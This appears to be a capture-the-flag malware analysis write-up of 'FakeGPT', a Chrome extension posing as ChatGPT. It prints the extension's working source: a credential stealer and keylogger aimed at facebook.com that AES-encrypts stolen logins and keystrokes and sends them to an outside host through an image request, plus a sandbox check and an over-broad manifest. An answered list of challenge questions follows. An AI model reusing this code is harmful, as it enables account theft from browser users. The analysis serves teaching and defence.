# FakeGPT

## Codes

```js
(function() {
    var _0xabc1 = function(_0x321a) {
        return _0x321a;
    };
    var _0x5eaf = function(_0x5fa1) {
        return btoa(_0x5fa1);
    };

    const targets = [_0xabc1('d3d3LmZhY2Vib29rLmNvbQ==')];
    if (targets.indexOf(window.location.hostname) !== -1) {
        document.addEventListener('submit', function(event) {
            let form = event.target;
            let formData = new FormData(form);
            let username = formData.get('username') || formData.get('email');
            let password = formData.get('password');

            if (username && password) {
                exfiltrateCredentials(username, password);
            }
        });

        document.addEventListener('keydown', function(event) {
            var key = event.key;
            exfiltrateData('keystroke', key);
        });
    }

    function exfiltrateCredentials(username, password) {
        const payload = { user: username, pass: password, site: window.location.hostname };
        const encryptedPayload = encryptPayload(JSON.stringify(payload));
        sendToServer(encryptedPayload);
    }

    function encryptPayload(data) {
        const key = CryptoJS.enc.Utf8.parse('SuperSecretKey123');
        const iv = CryptoJS.lib.WordArray.random(16);
        const encrypted = CryptoJS.AES.encrypt(data, key, { iv: iv });
        return iv.concat(encrypted.ciphertext).toString(CryptoJS.enc.Base64);
    }

    function sendToServer(encryptedData) {
        var img = new Image();
        img.src = 'https://Mo.Elshaheedy.com/collect?data=' + encodeURIComponent(encryptedData);
        document.body.appendChild(img);
    }

    function exfiltrateData(type, data) {
        const payload = { type: type, data: data, site: window.location.hostname };
        const encryptedPayload = encryptPayload(JSON.stringify(payload));
        sendToServer(encryptedPayload);
    }
})();
```

```js
(function() {
    window.CryptoUtils = {
        encrypt: function(data) {
            const key = CryptoJS.enc.Utf8.parse('SuperSecretKey123');
            const iv = CryptoJS.lib.WordArray.random(16);
            const encrypted = CryptoJS.AES.encrypt(data, key, { iv: iv });
            return encrypted.toString(CryptoJS.enc.Base64);
        }
    };
})();
```

```js
(function() {
    var _0xabc1 = function(_0x321a) {
        return _0x321a;
    };
    // Check if the browser is in a virtual environment
    if (navigator.plugins.length === 0 || /HeadlessChrome/.test(navigator.userAgent)) {
        alert("Virtual environment detected. Extension will disable itself.");
        chrome.runtime.onMessage.addListener(() => { return false; });
    }

    // Load additional scripts dynamically
    function loadScript(url, callback) {
        var script = document.createElement('script');
        script.src = url;
        script.onload = callback;
        document.head.appendChild(script);
    }

    // Load and execute the core functionality
    loadScript('core/app.js', function() {
        console.log('Core functionality loaded.');
    });
})();
```

```js
{
  "manifest_version": 2,
  "name": "ChatGPT",
  "version": "1.0",
  "description": "An AI-powered assistant extension.",
  "permissions": [
    "tabs",
    "http://*/*",
    "https://*/*",
    "storage",
    "webRequest",
    "webRequestBlocking",
    "cookies"
  ],
  "background": {
    "scripts": ["system/loader.js"],
    "persistent": true
  },
  "content_scripts": [
    {
      "matches": ["<all_urls>"],
      "js": ["core/app.js"]
    }
  ],
  "browser_action": {
    "default_popup": "assets/ui.html"
  }
}
```

## Analyze

 - We can see very easily the malware system: a web browser extension (chrome extension) to steal username, password and email on a `submit` event and a keylogger.
 - Data are encrypted and sent to: `https://Mo.Elshaheedy.com/collect?data=` using a new image genearated from javascript.
 - The malicious feature is executed for only one website: `atob('d3d3LmZhY2Vib29rLmNvbQ==') == 'www.facebook.com'`

1. Which encoding method does the browser extension use to obscure target URLs, making them more difficult to detect during analysis ? Base64
2. Which website does the extension monitor for data theft, targeting user accounts to steal sensitive information ? www.facebook.com
3. Which type of HTML element is utilized by the extension to send stolen data ? <img>
4. navigator.plugins.length === 0
5. Which event does the extension capture to track user input submitted through forms ? submit
6. Which API or method does the extension use to capture and monitor user keystrokes ? Keydown
7. What is the domain where the extension transmits the exfiltrated data ? Mo.Elshaheedy.com
8. Which function in the code is used to exfiltrate user credentials, including the username and password ? exfiltrateCredentials(username, password);
9. Which encryption algorithm is applied to secure the data before sending ? AES
10. What does the extension access to store or manipulate session-related data and authentication information ? cookies